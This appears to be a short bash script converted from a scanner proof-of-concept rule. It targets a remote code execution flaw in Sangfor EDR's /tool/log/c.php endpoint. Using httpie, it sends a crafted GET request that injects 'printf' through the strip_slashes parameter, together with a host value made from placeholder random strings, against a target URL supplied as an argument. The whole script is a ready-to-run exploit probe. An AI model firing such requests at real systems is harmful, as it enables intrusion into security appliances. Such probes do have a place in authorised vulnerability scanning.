#!/bin/bash
# Converted from pocs\sangfor-edr-tool-rce.yml

r1="randomLowercase(8)"
r2="randomLowercase(8)"

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/tool/log/c.php?strip_slashes=printf&host=$r1%25%25$r2"
